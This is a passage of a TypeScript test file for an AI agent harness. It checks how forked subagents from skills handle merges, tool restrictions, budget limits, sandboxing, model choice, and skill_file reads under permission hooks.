    expect(await t.done).toEqual({ state: "done", text: "done\n\nMerged 1 file from t1: new.txt (added)." });
    expect([w.atMerge, w.added(), t.round]).toEqual([[[true, false]], true, { merged: true }]);
    expect(w.child()).toMatchObject({ parent: "t1", writes: true, background: false, description: "skill deploy", state: "done", answer: INTO_ROUND });
    expect(w.child()).not.toHaveProperty("round");
    // The filled text is its whole task; the round then answers with its answer in the skill's place, before the note.
    expect(worker.seen.map((m) => m[0]!.parts)).toEqual([
      ...[0, 1].map(() => [{ type: "text", text: "Add new.txt.\n" }]),
      [{ type: "text", text: "/deploy new.txt" }, { type: "text", text: INTO_ROUND, from: "skill" }, { type: "text", text: noteBefore("look at b.txt"), from: "note" }],
    ]);
    expect([w.tasks.free, w.asked, w.said, w.onHost, w.tasks.wakes(), w.tasks.take()]).toEqual([1, [], [], [], false, []]);
  });

  it("loop round fork: a no to the round's merge leaves the project as it was, though its subagent's went into the round's copy", async () => {
    const worker = new FakeProvider("w", [ADD, reply("added it"), reply("done")]);
    const owners: (string | undefined)[] = [];
    const w = await forked({ worker, mode: "ask", ask: async (_s, _d, owner) => (owners.push(owner?.name), owner?.id === "t2") });
    const t = w.start(fork("Add new.txt."));
    expect(await t.done).toEqual({ state: "done", text: `done\n\n${nothingMerged("t1", NOT_MERGED.userNo, true)}` });
    expect([owners, w.atMerge, w.added(), t.round]).toEqual([["t2 (skill deploy)", "t1 (loop round 1)"], [[true, false]], false, {}]);
  });

  it("loop round fork: a subagent whose agent only reads has the reading tools and skill_file alone, in the round's copy", async () => {
    const worker = new Held();
    const w = await forked({ worker });
    const t = w.start(fork("Look.", "agent: Explore\n"));
    await asked(worker, 1);
    expect(worker.asked[0]!.tools.map((s) => s.name)).toEqual([...SUBAGENT_TOOLS.map((s) => s.spec.name), "skill_file"]);
    expect([w.child().writes, w.child().parent]).toEqual([undefined, "t1"]);
    // Changed after the round's copy was made, so only a read of the project would see it.
    writeFileSync(path.join(w.project, "a.txt"), "later\n");
    worker.answer(callTool("c1", "read_file", { path: "a.txt" }));
    await asked(worker, 2);
    expect(results(worker.asked[1]!.messages)).toEqual(["     1\told"]);
    worker.answer("seen");
    await asked(worker, 3);
    worker.answer("done");
    expect((await t.done).state).toBe("done");
    expect([w.atMerge, w.asked, readFileSync(path.join(w.project, "a.txt"), "utf8")]).toEqual([[[false, false]], [], "later\n"]);
  });

  it("loop round fork: the tools it takes away are missing for its subagent, and the round has and is told of them still", async () => {
    const seen: { tools: string[]; named: string | undefined }[] = [];
    const worker: Provider = { id: "fake:w", complete: async (r) => (seen.push({ tools: r.tools.map((s) => s.name), named: r.system.split("\n").find((l) => l.startsWith("Your tools include ")) }), reply("done")) };
    const w = await forked({ worker });
    expect(await w.start(fork("Deploy it.", 'disallowed-tools: [Edit, "Write(docs/*)"]\n')).done).toMatchObject({ state: "done" });
    expect(seen).toEqual([
      { tools: ["read_file", "find_files", "search_files", "skill_file"], named: "Your tools include read_file, find_files, search_files and skill_file. Call them directly." },
      { tools: [...NAMES, "delegate", "report_stuck", "skill_file"], named: `Your tools include ${NAMES.join(", ")}, delegate, report_stuck and skill_file. Call them directly.` },
    ]);
    expect(w.said).toEqual(['t1: /deploy takes the whole write_file tool away for "Write(docs/*)": Tachikoma cannot take away part of a tool.']);
  });

  it("loop round fork: its subagent, writing or reading, is not offered report_stuck or next_wait, and the round is", async () => {
    for (const agent of ["", "agent: Explore\n"]) {
      const offered: string[][] = [];
      const worker: Provider = { id: "fake:w", complete: async (r) => (offered.push(r.tools.map((s) => s.name)), reply("done")) };
      const w = await forked({ worker });
      const nextWait = nextWaitTool(60_000, 7_200_000, () => {});
      await w.start(fork("Deploy it.", agent), "", { nextWait }).done;
      expect(offered.map((o) => [o.includes("report_stuck"), o.includes("next_wait")])).toEqual([[false, false], [true, true]]);
    }
  });

  it("loop round fork: when its subagent fails, or the user stops that alone, the round is told so and answers", async () => {
    for (const [stop, said, why] of [
      [false, "t2 failed: it ended without an answer", NOT_MERGED.failed],
      [true, "t2 was stopped by the user before it finished.", NOT_MERGED.stopped],
    ] as const) {
      const worker = new Held();
      const w = await forked({ worker });
      const t = w.start(fork("Deploy it."));
      await asked(worker, 1);
      if (stop) w.tasks.stop("t2");
      worker.answer(""); // no answer, or one that comes too late
      await asked(worker, 2);
      expect(text(worker.asked[1]!.messages)).toBe(`/deploy|${said}\n\n${nothingMerged("t2", why, false)}`);
      worker.answer("done");
      expect(await t.done).toMatchObject({ state: "done" });
      expect([t.round, w.said]).toEqual([{}, []]);
    }
  });

  it.each(["user", "tool"] as const)("loop round fork: a stop by the %s while its subagent runs stops both, and the round names it", async (by) => {
    const worker = new Held();
    const w = await forked({ worker });
    const t = w.start(fork("Add new.txt."));
    await asked(worker, 1);
    worker.answer(ADD);
    await asked(worker, 2);
    expect(w.tasks.stop("t1", by)).toBe(true);
    expect((await t.done).state).toBe("stopped");
    expect([w.child().state, t.round, w.said, w.atMerge, w.added(), worker.asked.length]).toEqual(["stopped", { stoppedBy: by }, [], [], false, 2]);
    expect(w.tasks.running).toBe(0);
  });

  it("loop round fork: a spending stop while its subagent runs stops both, told as the limit", async () => {
    const budget = new Budget({ limits: { cost: UNITS_PER_DOLLAR } });
    const worker = new Held();
    const w = await forked({ worker, budget });
    budget.addStopper(() => w.tasks.budgetStop(budget.snapshot().blocked!));
    const t = w.start(fork("Add new.txt."));
    await asked(worker, 1);
    budget.settle({ usd: 1 });
    expect((await t.done).text.split("\n")[0]).toBe(subagentStopped("t1", "cost"));
    expect([w.child().state === "running", t.round, w.said, worker.asked.length]).toEqual([false, { limit: "cost" }, [], 1]);
  });

  it("loop round fork: a time limit stands still while its subagent has a question open, the round only waiting for it", async () => {
    let now = 0;
    let timer: { at: number; fn: () => void } | undefined;
    const budget = new Budget({ limits: { time: 1000 }, now: () => now, setTimer: (fn, ms) => (timer = { at: now + ms, fn }), clearTimer: () => (timer = undefined) });
    const pass = (ms: number) => {
      now += ms;
      if (timer && now >= timer.at) timer.fn();
    };
    let opened!: (id: string | undefined) => void;
    const open = new Promise<string | undefined>((resolve) => (opened = resolve));
    let answer!: () => void;
    // The merge questions: the subagent's stays open until `answer`, told to the controller as the window tells it.
    const ask: Ask = async (_s, _d, owner) => {
      if (owner?.id === "t1") return true;
      pass(400); // it works until it asks, so this counts
      const closed = budget.question(owner?.id);
      await new Promise<void>((resolve) => ((answer = resolve), opened(owner?.id)));
      closed();
      return true;
    };
    const w = await forked({ worker: new FakeProvider("w", [ADD, reply("added it"), reply("done")]), mode: "ask", budget, ask });
    budget.addStopper(() => w.tasks.budgetStop(budget.snapshot().blocked!));
    const t = w.start(fork("Add new.txt."));
    expect(await open).toBe("t2");
    pass(5000);
    expect(budget.snapshot().time.used).toBe(400);
    answer();
    expect((await t.done).state).toBe("done");
    expect([t.round, w.added(), budget.snapshot().time.used]).toEqual([{ merged: true }, true, 400]);
  });

  it("loop round fork: a limit used up before its subagent starts starts none, told as the limit", async () => {
    const budget = new Budget({ limits: { requests: 1 } });
    const worker = new FakeProvider("w", []);
    const w = await forked({ worker, budget, launch: { make: () => new Held(GPT), ask: async () => (budget.takeRequest(), true) } });
    const t = w.start(fork("Deploy it.", `model: ${GPT}\n`));
    expect((await t.done).text.split("\n")[0]).toBe(subagentStopped("t1", "requests"));
    expect([t.round, w.tasks.all.length, w.said, worker.seen]).toEqual([{ limit: "requests" }, 1, [], []]);
  });

  it.each([["", undefined], [", and one that used up the session's last request ends the round with the limit", 1]] as const)("loop round fork: its subagent's requests count as the round's on the loop's ledger%s", async (_name, requests) => {
    const budget = new Budget(requests ? { limits: { requests } } : {});
    const meter = new Meter(budget, "openrouter:some/model", (async () => new Response("{}")) as typeof fetch);
    const worker: Provider = { id: meter.provider, complete: (r) => meter.run(r, async ({ signal }) => (await meter.fetch("https://api.test/v1", { signal: signal! }), reply("done"))) };
    const w = await forked({ worker, budget });
    const rows: string[] = [];
    const ledger = new Ledger({ add: (row) => rows.push(row.row), time: () => 0, stop: () => {}, limits: () => ({}) });
    ledger.ready();
    const t = inLoop({ kind: "every", ledger, budget }, () => w.start(fork("Deploy it.")));
    await t.done;
    expect([w.child().state, t.state, t.round]).toEqual(["done", ...(requests ? ["failed", { limit: "requests" }] : ["done", {}])]);
    expect(rows).toEqual(requests ? ["sent", "settled"] : ["sent", "settled", "sent", "settled"]);
  });

  it("loop round fork: its command is asked about in the round's name, and a no starts no subagent", async () => {
    const owners: (string | undefined)[] = [];
    const worker = new FakeProvider("w", []);
    const w = await forked({ worker, sandbox: "box", mode: "ask", ask: async (_s, _d, owner) => (owners.push(owner?.name), false) });
    const t = w.start(fork("Now !`echo one`"));
    expect((await t.done).state).toBe("failed");
    expect([owners, t.round, w.said]).toEqual([["t1 (loop round 1)"], { skillNotRun: true }, [`t1: ${failed("echo one")}`]]);
    expect([w.tasks.all.length, w.ran, w.onHost, worker.seen]).toEqual([1, [], [], []]);
  });

  it("loop round fork: a UserPromptExpansion hook that blocks it starts no subagent", async () => {
    const hook = hookOf({ decision: "block", reason: "not now" });
    const worker = new FakeProvider("w", []);
    const w = await forked({ worker, hooks: hook.hooks });
    const t = w.start(fork("Deploy it."));
    expect((await t.done).state).toBe("failed");
    expect([t.round, w.said, w.tasks.all.length, worker.seen]).toEqual([{ skillNotRun: true }, ["t1: A UserPromptExpansion hook blocked /deploy: not now"], 1, []]);
  });

  it("loop round fork: its own model runs its subagent, asked about in the round's name, the round then answering on its own", async () => {
    const [worker, other] = [new FakeProvider("w", [reply("done")]), new FakeProvider("o", [reply("deployed")])];
    const questions: unknown[] = [];
    const w = await forked({ worker, launch: { make: () => other, ask: async (q, owner) => (questions.push(q, owner.name), true) } });
    expect(await w.start(fork("Deploy it.", `model: ${GPT}\n`)).done).toMatchObject({ state: "done" });
    expect([questions, other.seen.length, worker.seen.length, w.child().model, w.said]).toEqual([[QUESTION, "t1 (loop round 1)"], 1, 1, other.id, []]);
  });

  it("loop round fork: a model with no price is not used for its subagent once the other limits are taken away while it is asked about", async () => {
    const budget = new Budget({ limits: { cost: UNITS_PER_DOLLAR, requests: 5 } });
    const worker = new FakeProvider("w", [reply("deployed"), reply("done")]);
    const other = new Held(GPT);
    const w = await forked({
      worker, budget,
      launch: { make: () => other, unpriced: (spec) => budget.unpriced([spec]), ask: async () => (budget.set("requests", undefined), true) },
    });
    expect(await w.start(fork("Deploy it.", `model: ${GPT}\n`)).done).toMatchObject({ state: "done" });
    expect([other.asked.length, worker.seen.length, w.said]).toEqual([0, 2, [`t1: /deploy's subagent stays on ${worker.id}: ${NO_PRICE}`]]);
  });

  it("loop round fork: at a no to its model its subagent runs on the subagents' model as it is now, which the skill's line names", async () => {
    const [worker, now] = [new FakeProvider("w", [reply("done")]), new FakeProvider("now", [reply("deployed")])];
    const w = await forked({ worker, launch: { make: () => new Held(GPT), ask: async () => false } });
    const t = w.start(fork("Deploy it.", `model: ${GPT}\n`));
    w.tasks.setWorker(() => now); // changed in the window once the round had its own
    expect(await t.done).toMatchObject({ state: "done" });
    expect([now.seen.length, worker.seen.length, w.child().model, w.said]).toEqual([1, 1, now.id, [`t1: /deploy's subagent stays on ${now.id}: you said no to ${GPT}.`]]);
  });

  it("loop round fork: its model takes part from its choosing, before its commands are asked about, until its subagent has ended", async () => {
    const [worker, other] = [new Held(OPUS), new Held(GPT)];
    const seen: string[][] = [];
    const w = await forked({
      worker, sandbox: "box", mode: "ask", ask: async () => (seen.push(w.tasks.takingPart()), true),
      launch: { make: () => other, ask: async () => (seen.push(w.tasks.takingPart()), true) },
    });
    const t = w.start(fork("!`echo one`", `model: ${GPT}\nagent: Explore\n`));
    await asked(other, 1);
    expect([...seen, w.tasks.takingPart()]).toEqual([[OPUS], [OPUS, GPT], [OPUS, GPT]]);
    other.answer("seen");
    await asked(worker, 1);
    expect(w.tasks.takingPart()).toEqual([OPUS]);
    worker.answer("done");
    await t.done;
  });

  it("loop round fork: with the sandbox on its commands run in the round's box, and its subagent in a box of its own over a copy of the round's", async () => {
    const worker = new Held();
    const w = await forked({ worker, sandbox: "box", mode: "never" });
    const t = w.start(fork("Now !`add new.txt`"));
    await asked(worker, 1, BOXED_FORK_WAIT_MS);
    expect(w.ran).toEqual([{ command: "add new.txt", cwd: "/work" }]);
    expect(text(worker.asked[0]!.messages)).toBe("Now out of add new.txt\n");
    expect([existsSync(path.join(w.work("t2"), "new.txt")), w.added()]).toEqual([true, false]);
    worker.answer(callTool("c1", "shell", { command: "add more.txt" }));
    await asked(worker, 2);
    expect([existsSync(path.join(w.work("t2"), "more.txt")), existsSync(path.join(w.work("t1"), "more.txt")), w.onHost]).toEqual([true, false, []]);
    worker.answer("added it");
    await asked(worker, 3);
    expect(existsSync(path.join(w.work("t1"), "more.txt"))).toBe(true);
    worker.answer("done");
    await t.done;
    expect([w.boxes, w.onHost, w.asked, w.said]).toEqual([["t1", "t2"], [], [], []]);
  });

  // Piece 15a-1: a round reads the other files of the skill it was given with skill_file (tools/skill.ts, skillFileTool),
  // here skills a real registry loaded from folders on the disk, read by the real reader.
  // A skill in the skills folder `place`, its folder's name its name, with a reference.md holding `ref`.
  function skillIn(place: string, name: string, ref: string, front = "") {
    const folder = path.join(place, name);
    mkdirSync(folder, { recursive: true });
    writeFileSync(path.join(folder, "SKILL.md"), `---\nname: ${name}\ndescription: Deploys\n${front}---\nSee reference.md.\n`);
    writeFileSync(path.join(folder, "reference.md"), ref);
    return folder;
  }
  const skillsOf = (base: string) => path.join(base, ".tachikoma", "skills");
  const READ = callTool("r1", "skill_file", { file: "reference.md" });
  // The answers each of a subagent's calls was given.
  const given = (messages: Message[]) => messages.flatMap((m) => m.parts.flatMap((p) => (p.type === "tool_result" ? [p.output] : [])));
  // A model that gives `answers` in turn, and what each of its requests offered and named as tools, and was told of the calls,
  // with its whole instructions.
  function recorder(...answers: Turn[]) {
    const got: { tools: string[]; named: string; told: string[]; system: string }[] = [];
    const worker: Provider = {
      id: "fake:w",
      complete: async (r) => {
        got.push({ tools: r.tools.map((s) => s.name), named: r.system.split("\n").find((l) => l.startsWith("Your tools include ")) ?? "", told: given(r.messages), system: r.system });
        return answers.shift()!;
      },
    };
    return { worker, got };
  }
  // A model whose every subagent calls skill_file once, then ends; `before` is waited for before its call.
  const reader = (before?: () => Promise<void>): Provider => ({
    id: "fake:w",
    complete: async (r) => {
      if (given(r.messages).length) return reply("done");
      await before?.();
      return READ;
    },
  });

  it.each(["off", "box"] as const)("loop round skill file: with the sandbox %s, a round reads its skill's reference.md, no question asked, nothing of the skill in its copy", async (sandbox) => {
    const r = recorder(READ, reply("done"));
    const all = (dir: string) => (readdirSync(dir, { recursive: true }) as string[]).map((f) => f.split(path.sep).join("/")).sort();
    let copied: string[] = [];
    const w = await skilled({ worker: r.worker, sandbox, merge: async (copy, answer) => ((copied = all(copy.work)), { text: answer, keep: false }) });
    skillIn(skillsOf(w.project), "deploy", "the skill's reference");
    const before = all(w.project);
    const t = w.start((await w.open()).lookup("deploy")!);
    expect(await t.done).toEqual({ state: "done", text: "done" });
    expect(r.got.map((g) => [g.tools.at(-1), g.tools.filter((n) => n === "skill_file").length, g.named.endsWith(", report_stuck and skill_file. Call them directly.")])).toEqual([["skill_file", 1, true], ["skill_file", 1, true]]);
    expect(r.got[1]!.told).toEqual(["the skill's reference"]);
    expect([copied, all(w.project)]).toEqual([["a.txt", "sub", "sub/b.txt"], before]);
    expect([w.asked, w.judged, w.said, w.ran, w.onHost]).toEqual([[], [], [], [], []]);
  });

  it("loop round skill file: no other subagent has it: a round without a skill, a writer, a reader, one its round starts; a call by name reads nothing", async () => {
    vi.mocked(skillFile).mockClear();
    const how = { description: "d", background: true };
    for (const more of [{ writes: true as const, round: {} }, { writes: true as const }, {}]) {
      const r = recorder(READ, reply("done"));
      const w = await skilled({ worker: r.worker });
      skillIn(skillsOf(w.project), "deploy", "the skill's reference");
      await w.open();
      expect(await w.tasks.start("/deploy", { ...how, ...more }).done).toMatchObject({ state: "done" });
      expect(r.got.map((g) => g.tools.includes("skill_file") || g.named.includes("skill_file"))).toEqual([false, false]);
      expect(r.got[1]!.told).toEqual(["Unknown tool: skill_file"]);
    }
    for (const write of [true, false]) {
      const r = recorder(callTool("d1", "delegate", { description: "part", task: "do a part", write }), READ, reply("the part"), reply("done"));
      const w = await skilled({ worker: r.worker });
      skillIn(skillsOf(w.project), "deploy", "the skill's reference");
      expect(await w.start((await w.open()).lookup("deploy")!).done).toMatchObject({ state: "done" });
      expect(r.got.map((g) => g.tools.includes("skill_file"))).toEqual([true, false, false, true]);
      expect(r.got[2]!.told).toEqual(["Unknown tool: skill_file"]);
    }
    expect(skillFile).not.toHaveBeenCalled();
  });

  it("loop round skill file: two rounds at once, each with its own skill, read each its own reference.md", async () => {
    let here = 0;
    let both!: () => void;
    const together = new Promise<void>((resolve) => (both = resolve));
    const w = await skilled({ worker: reader(async () => (++here === 2 && both(), together)) });
    for (const name of ["one", "two"]) skillIn(skillsOf(w.project), name, `${name}'s reference`);
    const registry = await w.open();
    const rounds = ["one", "two"].map((name) => w.start(registry.lookup(name)!));
    for (const t of rounds) expect(await t.done).toMatchObject({ state: "done" });
    expect(rounds.map((t) => given(t.messages))).toEqual([["one's reference"], ["two's reference"]]);
  });

  it("loop round skill file: a built-in, a user's and a project's skill are read each from its own place, one listed as project: too", async () => {
    const [home, builtIn] = [tempDir("tachi-writers-home-"), tempDir("tachi-writers-builtin-")];
    const inCopy: boolean[] = [];
    const w = await skilled({ worker: reader(), merge: async (copy, answer) => (inCopy.push(existsSync(path.join(copy.work, ".tachikoma"))), { text: answer, keep: false }) });
    skillIn(builtIn, "shipped", "the built-in's");
    skillIn(skillsOf(home), "mine", "the user's");
    skillIn(skillsOf(home), "both", "the user's of both");
    skillIn(skillsOf(w.project), "ours", "the project's");
    skillIn(skillsOf(w.project), "both", "the project's of both");
    const registry = await w.open(home, [builtIn]);
    const skills = ["shipped", "mine", "both", "ours", "project:both"].map((name) => registry.lookup(name)!);
    expect(skills.map((s) => s.source)).toEqual(["builtin", "userSettings", "userSettings", "projectSettings", "projectSettings"]);
    const rounds = skills.map((skill) => w.start(skill));
    for (const t of rounds) expect(await t.done).toMatchObject({ state: "done" });
    expect(rounds.map((t) => given(t.messages))).toEqual([["the built-in's"], ["the user's"], ["the user's of both"], ["the project's"], ["the project's of both"]]);
    expect(inCopy).toEqual([false, false, false, false, false]);
  });

  it("loop round skill file: the skill stays the round's own, though the skills are read again with another now under its name", async () => {
    const worker = new Held();
    const w = await skilled({ worker });
    const first = skillIn(skillsOf(w.project), "deploy", "the first's");
    const registry = await w.open();
    const t = w.start(registry.lookup("deploy")!);
    await asked(worker, 1);
    const second = skillIn(skillsOf(w.project), "later", "the second's");
    writeFileSync(path.join(first, "SKILL.md"), "---\nname: renamed\ndescription: Deploys\n---\nSee reference.md.\n");
    writeFileSync(path.join(second, "SKILL.md"), "---\nname: deploy\ndescription: Deploys\n---\nSee reference.md.\n");
    await registry.read();
    expect(path.basename(registry.lookup("deploy")!.folder)).toBe("later");
    worker.answer(READ);
    await asked(worker, 2);
    expect(results(worker.asked[1]!.messages)).toEqual(["the first's"]);
    worker.answer("done");
    await t.done;
  });

  it("loop round skill file: a skill only the user may type, or one the model has only for some files, has its files read", async () => {
    for (const front of ["disable-model-invocation: true\n", "paths: src/**\n"]) {
      const w = await skilled({ worker: reader() });
      skillIn(skillsOf(w.project), "deploy", "the skill's reference", front);
      const t = w.start((await w.open()).lookup("deploy")!);
      expect(await t.done).toMatchObject({ state: "done" });
      expect(given(t.messages)).toEqual(["the skill's reference"]);
    }
  });

  it("loop round skill file: a skill that takes it away has it neither offered nor named, a call refused with nothing read; one that takes Read keeps it", async () => {
    for (const [front, has, told] of [
      ["disallowed-tools: [skill_file]\n", false, "Tool skill_file is not available for the rest of this turn."],
      ["disallowed-tools: [Read]\n", true, "the skill's reference"],
    ] as const) {
      vi.mocked(skillFile).mockClear();
      const r = recorder(READ, reply("done"));
      const w = await skilled({ worker: r.worker });
      skillIn(skillsOf(w.project), "deploy", "the skill's reference", front);
      expect(await w.start((await w.open()).lookup("deploy")!).done).toMatchObject({ state: "done" });
      expect(r.got.map((g) => [g.tools.includes("skill_file"), g.named.includes("skill_file"), g.tools.includes("read_file")])).toEqual([[has, has, !has], [has, has, !has]]);
      expect([r.got[1]!.told, vi.mocked(skillFile).mock.calls.length, w.said]).toEqual([[told], has ? 1 : 0, []]);
    }
  });

  // Piece 15a-2, guards: the hooks' ordinary rules for the tool, under its own name, as they were from its first day.
  // A round of the project's skill `deploy`, beside a skill `other`, whose model reads reference.md once: what the call
  // gave, and the files the reader was asked for.
  async function hooked(hooks: Hook[], more: Pick<Parameters<typeof skilled>[0], "mode" | "ask"> = {}) {
    vi.mocked(skillFile).mockClear();
    const r = recorder(READ, reply("done"));
    const w = await skilled({ worker: r.worker, hooks, ...more });
    for (const name of ["deploy", "other"]) skillIn(skillsOf(w.project), name, `${name}'s reference`);
    expect(await w.start((await w.open()).lookup("deploy")!).done).toMatchObject({ state: "done" });
    return { asked: w.asked, told: r.got[1]!.told, read: vi.mocked(skillFile).mock.calls.map((c) => c[1]) };
  }
  const before = (answer: object) => ({ hookSpecificOutput: { hookEventName: "PreToolUse", ...answer } });

  it("loop round skill file: a PreToolUse hook on skill_file blocks the read, and one on Skill or Read is not run for it", async () => {
    const no = before({ permissionDecision: "deny", permissionDecisionReason: "not here" });
    const [own, others] = [hookOf(no, "PreToolUse", ["skill_file"]), hookOf(no, "PreToolUse", ["Skill", "Read"])];
    expect(await hooked(others.hooks)).toEqual({ asked: [], told: ["deploy's reference"], read: ["reference.md"] });
    expect(await hooked([...own.hooks, ...others.hooks])).toEqual({ asked: [], told: ["not here"], read: [] });
    expect(own.got()).toMatchObject([{ agent_id: "t1", tool_name: "skill_file", tool_input: { file: "reference.md" } }]);
    expect(others.got()).toEqual([]);
  });

  it("loop round skill file: a hook's question about the read is put in the round's name, a no reading nothing; in never mode it is refused", async () => {
    const hook = hookOf(before({ permissionDecision: "ask", permissionDecisionReason: "check it" }), "PreToolUse", ["skill_file"]);
    const question = 'skill_file {"file":"reference.md"}';
    for (const [mode, yes] of [["ask", false], ["ask", true], ["project", false], ["auto", false]] as const) {
      const owners: (string | undefined)[] = [];
      const w = await hooked(hook.hooks, { mode, ask: async (_s, _d, owner) => (owners.push(owner?.name), yes) });
      expect(w).toEqual({ asked: [question], told: [yes ? "deploy's reference" : `The user declined: ${question}`], read: yes ? ["reference.md"] : [] });
      expect(owners).toEqual(["t1 (loop round 1)"]);
    }
    const never = "Not allowed in never mode: a PreToolUse hook asked for this call to be approved (check it).";
    expect(await hooked(hook.hooks, { mode: "never" })).toEqual({ asked: [], told: [never], read: [] });
  });

  it("loop round skill file: a hook's rewrite of file to another skill's is refused by the reader", async () => {
    const hook = hookOf(before({ updatedInput: { file: "../other/SKILL.md" } }), "PreToolUse", ["skill_file"]);
    const told = ["../other/SKILL.md is not inside the folder of the skill deploy."];
    expect(await hooked(hook.hooks)).toEqual({ asked: [], told, read: ["../other/SKILL.md"] });
  });

  it("loop round skill file: a PostToolUse hook is given the finished read's answer", async () => {
    const hook = hookOf({}, "PostToolUse", ["skill_file"]);
    expect(await hooked(hook.hooks)).toEqual({ asked: [], told: ["deploy's reference"], read: ["reference.md"] });
    expect(hook.got()).toMatchObject([{ agent_id: "t1", tool_name: "skill_file", tool_input: { file: "reference.md" }, tool_response: "deploy's reference" }]);
  });

  // Piece 2c-16 (W-1): as for read_file, the hook changes what the model is given of a read already made, and no more.
  it("loop round skill file: a PostToolUse hook's text goes to the model in place of the file's, and what is not text is not used, as for read_file", async () => {
    const after = (updatedToolOutput: unknown) => ({ hookSpecificOutput: { hookEventName: "PostToolUse", updatedToolOutput } });
    for (const [output, told] of [["a key was taken out", "a key was taken out"], [{ text: "no" }, "deploy's reference"]] as const) {
      const hook = hookOf(after(output), "PostToolUse", ["skill_file"]);
      expect(await hooked(hook.hooks)).toEqual({ asked: [], told: [told], read: ["reference.md"] });
      expect(hook.got()).toMatchObject([{ tool_name: "skill_file", tool_response: "deploy's reference" }]);
    }
    // One for Read is not run for it, and none reaches a file the reader refuses.
    const others = hookOf(after("not this"), "PostToolUse", ["Read"]);
    expect((await hooked(others.hooks)).told).toEqual(["deploy's reference"]);
    const outside = hookOf(before({ updatedInput: { file: "../other/SKILL.md" } }), "PreToolUse", ["skill_file"]);
    const never = hookOf(after("not this"), "PostToolUse", ["skill_file"]);
    expect((await hooked([...outside.hooks, ...never.hooks])).told).toEqual(["../other/SKILL.md is not inside the folder of the skill deploy."]);
    expect([others.got(), never.got()]).toEqual([[], []]);
  });

  // Piece 15a-3: the subagent a round's `context: fork` skill starts has the tool made for the round, and a subagent's
  // instructions name the tools it really has.
  const FORK = "context: fork\n";
  const EXPLORE = `${FORK}agent: Explore\n`;
  const READS = SUBAGENT_TOOLS.map((t) => t.spec.name);
  const searchMemory = defineTool("memory_search", "Searches.", z.object({ query: z.string() }), async () => "nothing");
  // A reader's whole instructions over `root`, their third line `line`, left out when there is none.
  const readerPrompt = (root: string, line?: string) => {
    const lines = subagentPrompt(root).split("\n");
    lines.splice(2, 1, ...(line === undefined ? [] : [line]));
    return lines.join("\n");
  };
  const told = (...names: string[]) =>
    `Your tools include ${names.length > 1 ? `${names.slice(0, -1).join(", ")} and ` : ""}${names.at(-1)}. Call them directly.`;
  // A round of the project's skill `deploy`, `front` in its file, its models' answers `answers` in turn: what each request
  // was given, and how often the reader of the skill's files was called.
  async function forkRound(front: string, answers: Turn[], more: Omit<Parameters<typeof forked>[0], "worker"> = {}) {
    vi.mocked(skillFile).mockClear();
    const r = recorder(...answers);
    const w = await forked({ worker: r.worker, ...more });
    skillIn(skillsOf(w.project), "deploy", "the skill's reference", front);
    expect(await w.start((await w.open()).lookup("deploy")!).done).toMatchObject({ state: "done" });
    return { ...w, got: r.got, reads: vi.mocked(skillFile).mock.calls.length };
  }

  it.each(["off", "box"] as const)("loop round skill file: with the sandbox %s, the writing subagent of a fork skill has the round's own, though the skills are read again as it is starting", async (sandbox) => {
    const r = recorder(READ, reply("deployed"), READ, reply("done"));
    let again!: () => Promise<void>;
    const w = await forked({ worker: r.worker, sandbox, launch: { make: () => new Held(GPT), ask: async () => (await again(), false) } });
    const first = skillIn(skillsOf(w.project), "deploy", "the first's", `${FORK}model: ${GPT}\n`);
    const registry = await w.open();
    again = async () => {
      const second = skillIn(skillsOf(w.project), "later", "the second's");
      writeFileSync(path.join(first, "SKILL.md"), "---\nname: renamed\ndescription: Deploys\n---\nSee reference.md.\n");
      writeFileSync(path.join(second, "SKILL.md"), "---\nname: deploy\ndescription: Deploys\n---\nSee reference.md.\n");
      await registry.read();
    };
    expect(await w.start(registry.lookup("deploy")!).done).toMatchObject({ state: "done" });
    expect(path.basename(registry.lookup("deploy")!.folder)).toBe("later");
    const has = [...NAMES, ...(sandbox === "box" ? ["shell", "shell_output", "stop_task"] : []), "skill_file"];
    expect(r.got.slice(0, 2).map((g) => g.tools)).toEqual([has, has]);
    expect(r.got[0]!.system).toBe(writerPrompt(sandbox === "box" ? "/work" : w.work("t2"), has));
    expect([r.got[1]!.told, r.got[3]!.told, w.asked]).toEqual([["the first's"], ["the first's"], []]);
  });

  it("loop round skill file: a reading subagent of a fork skill has it too, its instructions saying so, with memory on as well", async () => {
    const P1 = "You can only read, with read_file, find_files and search_files, and read the files of the skill you were given with skill_file. Call them directly.";
    const P2 = "You can only read, with read_file, find_files and search_files, read the files of the skill you were given with skill_file, and search long-term memory with memory_search. Call them directly.";
    for (const [memory, sandbox, line] of [[false, "off", P1], [true, "off", P2], [false, "box", P1]] as const) {
      const reading = memory ? [...SUBAGENT_TOOLS, searchMemory] : SUBAGENT_TOOLS;
      const w = await forkRound(EXPLORE, [READ, reply("seen"), reply("done")], { reading, sandbox, instructions: "Be kind." });
      expect(w.got[0]!.tools).toEqual([...reading.map((t) => t.spec.name), "skill_file"]);
      expect(w.got[0]!.system).toBe(`${readerPrompt(sandbox === "box" ? "/work" : w.work("t1"), line)}\n\nBe kind.`);
      expect([w.got[1]!.told, w.asked]).toEqual([["the skill's reference"], []]);
    }
  });

  it("loop round skill file: a reading subagent whose skill takes tools away is offered and told of those left, with none left of none", async () => {
    for (const [taken, memory, left] of [
      ["Read", false, ["find_files", "search_files", "skill_file"]],
      ['"skill*"', false, READS],
      ["memory_search", true, [...READS, "skill_file"]],
      ['"*"', true, []],
    ] as const) {
      const w = await forkRound(`${EXPLORE}disallowed-tools: [${taken}]\n`, [reply("seen"), reply("done")], memory ? { reading: [...SUBAGENT_TOOLS, searchMemory] } : {});
      expect(w.got[0]!.tools).toEqual(left);
      expect(w.got[0]!.system).toBe(readerPrompt(w.work("t1"), left.length ? told(...left) : undefined));
    }
  });

  it("loop round skill file: a fork skill that takes it away takes it from its subagent, a call refused with nothing read, and the round keeps it", async () => {
    for (const [agent, left] of [[FORK, NAMES], [EXPLORE, READS]] as const) {
      const w = await forkRound(`${agent}disallowed-tools: [skill_file]\n`, [READ, reply("tried"), reply("done")]);
      expect(w.got.map((g) => g.tools.includes("skill_file"))).toEqual([false, false, true]);
      expect([w.got[0]!.named, w.got[2]!.named.endsWith("report_stuck and skill_file. Call them directly.")]).toEqual([told(...left), true]);
      expect([w.got[1]!.told, w.reads]).toEqual([["Tool skill_file is not available in this session."], 0]);
    }
  });

  it("loop round skill file: a fork skill's subagent gets neither of the loop's tools with it, and one the round starts beside it does not get it", async () => {
    for (const write of [true, false]) {
      const w = await forkRound(FORK, [reply("deployed"), callTool("d1", "delegate", { description: "part", task: "do a part", write }), READ, reply("the part"), reply("done")]);
